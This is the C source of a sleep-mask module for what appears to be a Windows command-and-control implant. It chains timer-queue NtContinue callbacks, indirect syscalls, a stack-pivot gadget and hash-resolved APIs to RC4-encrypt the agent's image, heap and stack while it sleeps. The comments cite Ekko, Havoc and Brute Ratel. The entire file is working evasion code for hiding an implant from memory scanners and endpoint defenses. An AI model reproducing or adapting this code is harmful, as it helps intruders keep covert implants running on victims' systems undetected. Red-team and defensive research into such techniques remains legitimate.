/*
 * sleepmask.c — timer-queue sleep mask for the Windows C agent.
 *
 * Follows the Ekko sleep-mask design used by Havoc's SleepObf: a timer-queue
 * thread captures its own context, then a chain of NtContinue callbacks calls
 * NtProtectVirtualMemory, SystemFunction032 (RC4), NtWaitForSingleObject and
 * NtSetEvent from system code. On x64 Windows the native calls enter the
 * kernel through the `syscall; ret` instruction inside their own ntdll stub
 * and return to the timer dispatcher through a `pop rsp; ret` gadget, so no
 * agent image code executes while masked. If a clean stub or restore gadget
 * is unavailable, the chain falls back to the kernel32 and advapi32 entry
 * points. The main thread is blocked in WaitForSingleObject while the agent
 * image, tracked heap blocks and the calling thread's committed stack are
 * encrypted, so no agent code executes until the chain has decrypted and
 * restored every page. This matches the stack and heap encryption Brute Ratel
 * documents for its sleeping threads.
 *
 * The allocations containing code and data are found by VirtualQuery on a
 * function in the image and on the API table, plus the live in-memory PE module
 * registry, covering PE executables, DLLs, PICO containers and loaders that
 * map code and data separately. The stack allocation is found from a local
 * variable and masked from its lowest committed region to the allocation end.
 * The per-region original protections are restored after decryption.
 *
 * Timer callbacks are created inactive and armed only after every operation is
 * queued, so a timer-queue allocation failure cannot leave a partially armed
 * chain. The timer chain's CONTEXT/USTRING scratch lives in a raw VirtualAlloc
 * control block outside the CRT heap list, so the main thread's stack can be
 * encrypted while it waits. The chain only runs code in ntdll, kernel32 and
 * advapi32 (cryptsp via the advapi32 forwarder), the same external-code
 * requirement as Ekko.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "api.h"
#include "api_hash.h"
#include "heap.h"
#include "image.h"
#include "ndll.h"
#include "sleepmask.h"
#include "sleepmask_layout.h"
#include "thread.h"

#include <windows.h>

#include <stddef.h>
#include <stdint.h>
#include <string.h>

#ifndef WT_EXECUTEINTIMERTHREAD
#define WT_EXECUTEINTIMERTHREAD 0x00000020
#endif

typedef HANDLE(WINAPI *sm_create_queue_fn)(VOID);
typedef BOOL(WINAPI *sm_create_timer_fn)(PHANDLE, HANDLE, WAITORTIMERCALLBACK,
                                         PVOID, DWORD, DWORD, ULONG);
typedef BOOL(WINAPI *sm_change_timer_fn)(HANDLE, HANDLE, DWORD, DWORD);
typedef BOOL(WINAPI *sm_delete_queue_ex_fn)(HANDLE, HANDLE);
typedef LONG(NTAPI *sm_system_function032_fn)(void *, void *);

typedef struct {
  uint32_t length;
  uint32_t maximum_length;
  void *buffer;
} sm_ustring;

typedef struct {
  sm_system_function032_fn system_function032;
  sm_ustring key;
} sm_heap_ctx;

/*
 * One indirect-syscall callback. NtContinue starts the ntdll stub's syscall
 * instruction with RSP at `restore`: [RSP] is the stub's `ret` target, [RSP +
 * 0x28] is the fifth argument, and the `pop rsp; ret` gadget at [RSP] pivots
 * to `pivot`, whose return slot is the captured timer-dispatcher address.
 */
typedef struct {
  _Alignas(16) uint64_t pad;
  uint64_t restore;
  uint64_t pivot;
  uint64_t shadow[3];
  uint64_t arg5;
  uintptr_t arg_base;
  size_t arg_size;
  uint64_t tail;
} sm_syscall_frame;

_Static_assert(offsetof(sm_syscall_frame, restore) == 8u,
               "syscall frame return slot");
_Static_assert(offsetof(sm_syscall_frame, pivot) == 16u,
               "syscall frame restore stack");
_Static_assert(offsetof(sm_syscall_frame, arg5) == 48u,
               "syscall frame fifth argument");
_Static_assert(offsetof(sm_syscall_frame, arg_base) == 56u,
               "syscall frame base slot");
_Static_assert(offsetof(sm_syscall_frame, arg_size) == 64u,
               "syscall frame size slot");
_Static_assert(sizeof(sm_syscall_frame) % 16u == 0u,
               "syscall frame stride keeps stack alignment");

/*
 * Timer-chain state lives in a separate untracked allocation so the main
 * thread's stack can be encrypted while it waits. The chain runs on a timer
 * thread and reads only this block, never the masked stack.
 */
typedef struct {
  uint8_t key[C2_SM_KEY_BYTES];
  sm_ustring imgs[C2_SM_MAX_ALLOCS];
  sm_ustring k;
  sm_heap_ctx heap_ctx;
  CONTEXT captured;
  CONTEXT ops[C2_SM_MAX_OPS];
  _Alignas(16) sm_syscall_frame frames[C2_SM_MAX_OPS];
  DWORD old_protect;
  LARGE_INTEGER wait_timeout;
} sm_control;

typedef struct {
  int available;
  void *restore;
  uint32_t protect_ssn;
  uint32_t wait_ssn;
  uint32_t set_event_ssn;
  void *protect_rip;
  void *wait_rip;
  void *set_event_rip;
} sm_syscalls;

_Static_assert(sizeof(void *) == sizeof(WAITORTIMERCALLBACK),
               "timer callback pointers must match object pointer size");

int c2_win_sleepmask_available(void) {
  return 1;
}

/* Timer callbacks have a fixed signature; the system routines are called
 * through this copy rather than a direct incompatible function-pointer cast. */
static WAITORTIMERCALLBACK sm_callback(void *fn) {
  WAITORTIMERCALLBACK cb = NULL;
  memcpy(&cb, &fn, sizeof(cb));
  return cb;
}

static int sm_add_op(CONTEXT *ops, size_t *count, const CONTEXT *base,
                     void *rip, uint64_t rcx, uint64_t rdx, uint64_t r8,
                     uint64_t r9) {
  if (ops == NULL || count == NULL || base == NULL || rip == NULL ||
      base->Rsp <= sizeof(uint64_t) || *count >= C2_SM_MAX_OPS)
    return -1;
  CONTEXT *op = &ops[*count];
  memcpy(op, base, sizeof(*op));
  /* RtlCaptureContext captures the timer thread as if it returned to the
   * dispatcher; make room for the return address a real call would push. */
  op->Rip = (DWORD64)(uintptr_t)rip;
  op->Rsp = base->Rsp - sizeof(uint64_t);
  op->Rcx = (DWORD64)rcx;
  op->Rdx = (DWORD64)rdx;
  op->R8 = (DWORD64)r8;
  op->R9 = (DWORD64)r9;
  (*count)++;
  return 0;
}

static int sm_claim_syscall(sm_control *ctl, size_t *count, const CONTEXT *base,
                            void *restore, void *rip, uint32_t ssn,
                            sm_syscall_frame **frame_out, CONTEXT **op_out) {
  if (ctl == NULL || count == NULL || base == NULL || restore == NULL ||
      rip == NULL || frame_out == NULL || op_out == NULL ||
      base->Rsp <= sizeof(uint64_t) || *count >= C2_SM_MAX_OPS)
    return -1;
  sm_syscall_frame *frame = &ctl->frames[*count];
  CONTEXT *op = &ctl->ops[*count];
  c2_secure_zero(frame, sizeof(*frame));
  frame->restore = (uint64_t)(uintptr_t)restore;
  frame->pivot = (uint64_t)base->Rsp - sizeof(uint64_t);
  memcpy(op, base, sizeof(*op));
  op->Rip = (DWORD64)(uintptr_t)rip;
  op->Rsp = (DWORD64)(uintptr_t)((uint8_t *)frame + sizeof(uint64_t));
  op->Rax = (DWORD64)ssn;
  op->Rcx = 0;
  op->R10 = 0;
  op->Rdx = 0;
  op->R8 = 0;
  op->R9 = 0;
  op->R11 = 0;
  (*count)++;
  *frame_out = frame;
  *op_out = op;
  return 0;
}

static int sm_add_syscall(sm_control *ctl, size_t *count, const CONTEXT *base,
                          const sm_syscalls *sc, void *rip, uint32_t ssn,
                          uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4) {
  sm_syscall_frame *frame = NULL;
  CONTEXT *op = NULL;
  if (sc == NULL || sc->restore == NULL)
    return -1;
  if (sm_claim_syscall(ctl, count, base, sc->restore, rip, ssn, &frame, &op) !=
      0)
    return -1;
  (void)frame;
  op->R10 = (DWORD64)a1;
  op->Rdx = (DWORD64)a2;
  op->R8 = (DWORD64)a3;
  op->R9 = (DWORD64)a4;
  return 0;
}

static int sm_add_protect_syscall(sm_control *ctl, size_t *count,
                                  const CONTEXT *base, const sm_syscalls *sc,
                                  uintptr_t base_addr, size_t size,
                                  uint32_t protect) {
  sm_syscall_frame *frame = NULL;
  CONTEXT *op = NULL;
  if (sc == NULL || sc->restore == NULL || sc->protect_rip == NULL)
    return -1;
  if (sm_claim_syscall(ctl, count, base, sc->restore, sc->protect_rip,
                       sc->protect_ssn, &frame, &op) != 0)
    return -1;
  frame->arg5 = (uint64_t)(uintptr_t)&ctl->old_protect;
  frame->arg_base = base_addr;
  frame->arg_size = size;
  op->R10 = (DWORD64)(uintptr_t)(HANDLE)-1;
  op->Rdx = (DWORD64)(uintptr_t)&frame->arg_base;
  op->R8 = (DWORD64)(uintptr_t)&frame->arg_size;
  op->R9 = (DWORD64)protect;
  return 0;
}

static void sm_resolve_syscalls(sm_syscalls *sc) {
  if (sc == NULL)
    return;
  c2_secure_zero(sc, sizeof(*sc));
  if (c2_win_syscall_lookup(C2_HASH_NTPROTECTVIRTUALMEMORY, &sc->protect_ssn,
                            &sc->protect_rip) != 0 ||
      c2_win_syscall_lookup(C2_HASH_NTWAITFORSINGLEOBJECT, &sc->wait_ssn,
                            &sc->wait_rip) != 0 ||
      c2_win_syscall_lookup(C2_HASH_NTSETEVENT, &sc->set_event_ssn,
                            &sc->set_event_rip) != 0)
    return;
  sc->restore = c2_win_syscall_restore_gadget();
  if (sc->restore == NULL)
    return;
  sc->available = 1;
}

static int sm_add_protect_op(sm_control *ctl, size_t *count,
                             const CONTEXT *base, const sm_syscalls *sc,
                             uintptr_t base_addr, size_t size,
                             uint32_t protect) {
  if (ctl == NULL || count == NULL || base == NULL || sc == NULL)
    return -1;
  if (sc->available)
    return sm_add_protect_syscall(ctl, count, base, sc, base_addr, size,
                                  protect);
  return sm_add_op(ctl->ops, count, base, (void *)c2_wa.virtual_protect,
                   (uint64_t)base_addr, (uint64_t)size, (uint64_t)protect,
                   (uint64_t)(uintptr_t)&ctl->old_protect);
}

static int sm_add_wait_op(sm_control *ctl, size_t *count, const CONTEXT *base,
                          const sm_syscalls *sc, HANDLE handle,
                          uint32_t milliseconds) {
  if (ctl == NULL || count == NULL || base == NULL || sc == NULL)
    return -1;
  if (sc->available) {
    ctl->wait_timeout.QuadPart = -(LONGLONG)milliseconds * 10000;
    return sm_add_syscall(ctl, count, base, sc, sc->wait_rip, sc->wait_ssn,
                          (uint64_t)(uintptr_t)handle, 0,
                          (uint64_t)(uintptr_t)&ctl->wait_timeout, 0);
  }
  return sm_add_op(ctl->ops, count, base, (void *)c2_wa.wait_for_single_object,
                   (uint64_t)(uintptr_t)handle, (uint64_t)milliseconds, 0, 0);
}

static int sm_add_set_event_op(sm_control *ctl, size_t *count,
                               const CONTEXT *base, const sm_syscalls *sc,
                               HANDLE handle) {
  if (ctl == NULL || count == NULL || base == NULL || sc == NULL)
    return -1;
  if (sc->available)
    return sm_add_syscall(ctl, count, base, sc, sc->set_event_rip,
                          sc->set_event_ssn, (uint64_t)(uintptr_t)handle, 0, 0,
                          0);
  return sm_add_op(ctl->ops, count, base, (void *)c2_wa.set_event,
                   (uint64_t)(uintptr_t)handle, 0, 0, 0);
}

static int sm_add_allocation(c2_sm_layout *layout, uintptr_t anchor) {
  if (layout == NULL || anchor == 0 || c2_wa.virtual_query == NULL)
    return -1;

  MEMORY_BASIC_INFORMATION mbi;
  c2_secure_zero(&mbi, sizeof(mbi));
  if (c2_wa.virtual_query((void *)anchor, &mbi, (SIZE_T)sizeof(mbi)) == 0)
    return -1;
  uintptr_t alloc_base = (uintptr_t)mbi.AllocationBase;
  if (alloc_base == 0)
    return -1;

  c2_sm_collector collector;
  int rc = c2_sm_collect_start(layout, alloc_base, &collector);
  if (rc != 0)
    return rc < 0 ? -1 : 0;
  for (;;) {
    c2_secure_zero(&mbi, sizeof(mbi));
    if (c2_wa.virtual_query((void *)collector.cursor, &mbi,
                            (SIZE_T)sizeof(mbi)) == 0)
      return -1;
    c2_sm_view view;
    view.base = (uintptr_t)mbi.BaseAddress;
    view.size = (size_t)mbi.RegionSize;
    view.protect = (uint32_t)mbi.Protect;
    view.committed = mbi.State == MEM_COMMIT;
    view.usable = (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) == 0;
    view.allocation_ended =
        mbi.State == MEM_FREE || (uintptr_t)mbi.AllocationBase != alloc_base;
    rc = c2_sm_collect_region(&collector, &view);
    if (rc < 0)
      return -1;
    if (rc > 0)
      break;
  }
  return c2_sm_collect_finish(&collector);
}

/*
 * Collect the committed part of the calling thread's stack allocation. The
 * allocation base is the reserved low end, which may be a guard or reserved
 * page; skip to the first committed usable region and walk upward to the
 * allocation end so the pages below the caller's frame are masked too.
 */
static int sm_add_stack(c2_sm_layout *layout, uintptr_t anchor) {
  if (layout == NULL || anchor == 0 || c2_wa.virtual_query == NULL)
    return -1;

  MEMORY_BASIC_INFORMATION mbi;
  c2_secure_zero(&mbi, sizeof(mbi));
  if (c2_wa.virtual_query((void *)anchor, &mbi, (SIZE_T)sizeof(mbi)) == 0)
    return -1;
  uintptr_t alloc_base = (uintptr_t)mbi.AllocationBase;
  if (alloc_base == 0)
    return -1;

  uintptr_t cursor = alloc_base;
  uintptr_t start = 0;
  for (;;) {
    c2_secure_zero(&mbi, sizeof(mbi));
    if (c2_wa.virtual_query((void *)cursor, &mbi, (SIZE_T)sizeof(mbi)) == 0)
      return -1;
    if (mbi.State == MEM_FREE || (uintptr_t)mbi.AllocationBase != alloc_base)
      return -1;
    uintptr_t base = (uintptr_t)mbi.BaseAddress;
    size_t size = (size_t)mbi.RegionSize;
    if (size == 0 || base + size <= base)
      return -1;
    if (mbi.State == MEM_COMMIT &&
        (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) == 0) {
      start = base;
      break;
    }
    cursor = base + size;
  }

  c2_sm_collector collector;
  int rc = c2_sm_collect_start_at(layout, alloc_base, start, &collector);
  if (rc != 0)
    return rc < 0 ? -1 : 0;
  for (;;) {
    c2_secure_zero(&mbi, sizeof(mbi));
    if (c2_wa.virtual_query((void *)collector.cursor, &mbi,
                            (SIZE_T)sizeof(mbi)) == 0)
      return -1;
    c2_sm_view view;
    view.base = (uintptr_t)mbi.BaseAddress;
    view.size = (size_t)mbi.RegionSize;
    view.protect = (uint32_t)mbi.Protect;
    view.committed = mbi.State == MEM_COMMIT;
    view.usable = (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) == 0;
    view.allocation_ended =
        mbi.State == MEM_FREE || (uintptr_t)mbi.AllocationBase != alloc_base;
    rc = c2_sm_collect_region(&collector, &view);
    if (rc < 0)
      return -1;
    if (rc > 0)
      break;
  }
  return c2_sm_collect_finish(&collector);
}

static int sm_heap_crypt(void *ptr, size_t size, void *ctx) {
  sm_heap_ctx *hc = (sm_heap_ctx *)ctx;
  if (hc == NULL || hc->system_function032 == NULL || ptr == NULL || size == 0)
    return -1;
  if (size > UINT32_MAX)
    return -1;
  sm_ustring data;
  data.length = (uint32_t)size;
  data.maximum_length = (uint32_t)size;
  data.buffer = ptr;
  return hc->system_function032(&data, &hc->key) == 0 ? 0 : -1;
}

static int sm_wait(HANDLE handle, DWORD timeout) {
  if (handle == NULL || c2_wa.wait_for_single_object == NULL)
    return 0;
  return c2_wa.wait_for_single_object(handle, timeout) == WAIT_OBJECT_0;
}

/* Delete the queue and wait until every timer callback has left the stack. */
static void sm_stop_queue(sm_delete_queue_ex_fn delete_queue, HANDLE queue,
                          HANDLE done) {
  if (delete_queue == NULL || queue == NULL)
    return;
  (void)delete_queue(queue, done);
  if (done != NULL)
    (void)sm_wait(done, C2_SM_QUEUE_DRAIN_TIMEOUT_MS);
}

int c2_win_sleepmask_sleep(unsigned seconds) {
  if (c2_win_api_ensure(C2_WIN_API_KERNEL32) != 0)
    return -1;
  if (c2_wa.virtual_query == NULL || c2_wa.virtual_protect == NULL ||
      c2_wa.create_event_a == NULL || c2_wa.set_event == NULL ||
      c2_wa.wait_for_single_object == NULL || c2_wa.close_handle == NULL)
    return -1;
  /* The image is encrypted in place, so no tracked worker may still be
   * executing agent code. The caller normally quiesces first; refusing here
   * keeps a direct or stager call from masking under a live worker. */
  if (c2_win_threads_idle() != 1)
    return -1;

  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  void *kernel32 = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
  if (ntdll == NULL || kernel32 == NULL)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0)
    return -1;
  void *advapi = c2_win_module_find_hash(C2_HASH_MOD_ADVAPI32);
  if (advapi == NULL)
    return -1;

  sm_create_queue_fn create_queue =
      (sm_create_queue_fn)c2_win_module_symbol_hash(
          kernel32, C2_HASH_CREATETIMERQUEUE, 0);
  sm_create_timer_fn create_timer =
      (sm_create_timer_fn)c2_win_module_symbol_hash(
          kernel32, C2_HASH_CREATETIMERQUEUETIMER, 0);
  sm_change_timer_fn change_timer =
      (sm_change_timer_fn)c2_win_module_symbol_hash(
          kernel32, C2_HASH_CHANGETIMERQUEUETIMER, 0);
  sm_delete_queue_ex_fn delete_queue =
      (sm_delete_queue_ex_fn)c2_win_module_symbol_hash(
          kernel32, C2_HASH_DELETETIMERQUEUEEX, 0);
  void *capture_context =
      c2_win_module_symbol_hash(ntdll, C2_HASH_RTLCAPTURECONTEXT, 0);
  void *nt_continue = c2_win_module_symbol_hash(ntdll, C2_HASH_NTCONTINUE, 0);
  sm_system_function032_fn system_function032 =
      (sm_system_function032_fn)c2_win_module_symbol_hash(
          advapi, C2_HASH_SYSTEMFUNCTION032, 0);
  if (create_queue == NULL || create_timer == NULL || change_timer == NULL ||
      delete_queue == NULL || capture_context == NULL || nt_continue == NULL ||
      system_function032 == NULL)
    return -1;

  sm_syscalls syscalls;
  sm_resolve_syscalls(&syscalls);
  uint32_t sleep_ms = c2_sm_sleep_ms(seconds);

  c2_sm_region regions[C2_SM_MAX_REGIONS];
  c2_sm_alloc allocs[C2_SM_MAX_ALLOCS];
  c2_sm_layout layout;
  c2_sm_layout_init(&layout, regions, C2_SM_MAX_REGIONS, allocs,
                    C2_SM_MAX_ALLOCS);
  if (sm_add_allocation(&layout, (uintptr_t)(void *)&c2_win_sleepmask_sleep) !=
          0 ||
      sm_add_allocation(&layout, (uintptr_t)(void *)&c2_wa) != 0)
    return -1;
  uintptr_t modules[C2_SM_MAX_ALLOCS];
  size_t module_count = 0;
  if (c2_win_module_bases(modules, C2_SM_MAX_ALLOCS, &module_count) != 0)
    return -1;
  for (size_t i = 0; i < module_count; i++) {
    if (sm_add_allocation(&layout, modules[i]) != 0)
      return -1;
  }
  /* The main thread's stack is encrypted alongside the image and heap, so
   * secrets on the stack are not readable while the agent sleeps. */
  volatile uintptr_t stack_anchor = 0;
  if (sm_add_stack(&layout, (uintptr_t)&stack_anchor) != 0)
    return -1;
  size_t required_ops = 0;
  if (c2_sm_ops_required(layout.alloc_count, layout.region_count,
                         &required_ops) != 0 ||
      required_ops > C2_SM_MAX_OPS)
    return -1;

  /* The timer chain runs on a timer thread and reads only this block, so the
   * main thread's stack can be encrypted while it waits. The block is a raw
   * VirtualAlloc, outside the CRT heap list, so it is not masked. */
  sm_control *ctl =
      (sm_control *)c2_win_alloc(NULL, sizeof(*ctl), PAGE_READWRITE);
  if (ctl == NULL)
    return -1;
  c2_secure_zero(ctl, sizeof(*ctl));
  if (c2_platform_random(ctl->key, sizeof(ctl->key)) != 0) {
    c2_win_free(ctl);
    return -1;
  }
  for (size_t i = 0; i < layout.alloc_count; i++) {
    ctl->imgs[i].length = (uint32_t)layout.allocs[i].size;
    ctl->imgs[i].maximum_length = (uint32_t)layout.allocs[i].size;
    ctl->imgs[i].buffer = (void *)layout.allocs[i].base;
  }
  ctl->k.length = (uint32_t)sizeof(ctl->key);
  ctl->k.maximum_length = (uint32_t)sizeof(ctl->key);
  ctl->k.buffer = ctl->key;
  ctl->heap_ctx.system_function032 = system_function032;
  ctl->heap_ctx.key = ctl->k;

  HANDLE timers[C2_SM_MAX_OPS];
  c2_secure_zero(timers, sizeof(timers));

  HANDLE h_sync = NULL;
  HANDLE h_wake = NULL;
  HANDLE h_delay = NULL;
  HANDLE h_done = NULL;
  HANDLE h_capture_timer = NULL;
  HANDLE h_sync_timer = NULL;
  HANDLE queue = NULL;
  int rc = -1;

  h_sync = c2_wa.create_event_a(NULL, FALSE, FALSE, NULL);
  h_wake = c2_wa.create_event_a(NULL, FALSE, FALSE, NULL);
  h_delay = c2_wa.create_event_a(NULL, FALSE, FALSE, NULL);
  h_done = c2_wa.create_event_a(NULL, TRUE, FALSE, NULL);
  if (h_sync == NULL || h_wake == NULL || h_delay == NULL || h_done == NULL)
    goto cleanup;

  queue = create_queue();
  if (queue == NULL)
    goto cleanup;

  /* Queue RtlCaptureContext directly as the timer callback so the captured
   * context's return slot belongs to the timer dispatcher, not to an agent
   * wrapper that would be encrypted when the next callback returns. */
  if (!create_timer(&h_capture_timer, queue, sm_callback(capture_context),
                    &ctl->captured, 0, 0, WT_EXECUTEINTIMERTHREAD))
    goto cleanup;
  if (!create_timer(&h_sync_timer, queue, sm_callback((void *)c2_wa.set_event),
                    h_sync, C2_SM_CAPTURE_DELAY_MS, 0, WT_EXECUTEINTIMERTHREAD))
    goto cleanup;
  if (!sm_wait(h_sync, C2_SM_CAPTURE_TIMEOUT_MS))
    goto cleanup;
  if (ctl->captured.Rip == 0 || ctl->captured.Rsp <= sizeof(uint64_t))
    goto cleanup;
  ctl->captured.ContextFlags = CONTEXT_ALL;

  /* Heap blocks are encrypted before the image so the timer chain only has to
   * mask the image itself; the main thread decrypts the heap after wake. */
  if (c2_win_heap_encrypt_all(sm_heap_crypt, &ctl->heap_ctx) != 0)
    goto cleanup;

  size_t op_count = 0;
  for (size_t i = 0; i < layout.alloc_count; i++) {
    if (sm_add_protect_op(ctl, &op_count, &ctl->captured, &syscalls,
                          layout.allocs[i].base, layout.allocs[i].size,
                          PAGE_READWRITE) != 0 ||
        sm_add_op(ctl->ops, &op_count, &ctl->captured,
                  (void *)system_function032,
                  (uint64_t)(uintptr_t)&ctl->imgs[i],
                  (uint64_t)(uintptr_t)&ctl->k, 0, 0) != 0)
      goto cleanup;
  }
  if (sm_add_wait_op(ctl, &op_count, &ctl->captured, &syscalls, h_delay,
                     sleep_ms) != 0)
    goto cleanup;
  for (size_t i = 0; i < layout.alloc_count; i++) {
    if (sm_add_op(ctl->ops, &op_count, &ctl->captured,
                  (void *)system_function032,
                  (uint64_t)(uintptr_t)&ctl->imgs[i],
                  (uint64_t)(uintptr_t)&ctl->k, 0, 0) != 0)
      goto cleanup;
  }
  for (size_t i = 0; i < layout.region_count; i++) {
    if (sm_add_protect_op(ctl, &op_count, &ctl->captured, &syscalls,
                          layout.regions[i].base, layout.regions[i].size,
                          layout.regions[i].protect) != 0)
      goto cleanup;
  }
  if (sm_add_set_event_op(ctl, &op_count, &ctl->captured, &syscalls, h_wake) !=
          0 ||
      op_count != required_ops)
    goto cleanup;

  /* Create every action timer inactive, then arm the whole chain only after
   * every timer handle exists. A queue-allocation failure therefore cannot
   * leave a partially built encryption/restoration chain. */
  for (size_t i = 0; i < op_count; i++) {
    if (!create_timer(&timers[i], queue, sm_callback(nt_continue), &ctl->ops[i],
                      INFINITE, 0, WT_EXECUTEINTIMERTHREAD))
      goto cleanup;
  }
  /* Arm in reverse order so timer 0 (the first encryption step) is armed last,
   * only after every decrypt and protection-restore timer is scheduled. */
  for (size_t i = op_count; i-- > 0;) {
    if (!change_timer(queue, timers[i], c2_sm_due_ms(i), 0))
      goto cleanup;
  }

  /* The first action timer is due after C2_SM_FIRST_ACTION_MS; reaching this
   * wait before it fires is what keeps agent code from running while the
   * image is encrypted. The last callback, SetEvent(h_wake), runs only after
   * the image has been decrypted and all original protections restored. */
  if (!sm_wait(h_wake, INFINITE))
    goto cleanup;

  rc = 0;

cleanup:
  if (rc != 0 && h_delay != NULL && c2_wa.set_event != NULL)
    (void)c2_wa.set_event(h_delay);
  if (queue != NULL)
    sm_stop_queue(delete_queue, queue, h_done);
  /* decrypt_all only touches blocks marked by a successful encrypt. */
  int heap_decrypt_rc = c2_win_heap_decrypt_all(sm_heap_crypt, &ctl->heap_ctx);
  if (rc == 0 && heap_decrypt_rc != 0)
    rc = -1;
  if (h_sync != NULL && c2_wa.close_handle != NULL)
    (void)c2_wa.close_handle(h_sync);
  if (h_wake != NULL && c2_wa.close_handle != NULL)
    (void)c2_wa.close_handle(h_wake);
  if (h_delay != NULL && c2_wa.close_handle != NULL)
    (void)c2_wa.close_handle(h_delay);
  if (h_done != NULL && c2_wa.close_handle != NULL)
    (void)c2_wa.close_handle(h_done);
  c2_secure_zero(timers, sizeof(timers));
  c2_secure_zero(ctl, sizeof(*ctl));
  (void)c2_win_free(ctl);
  return rc;
}
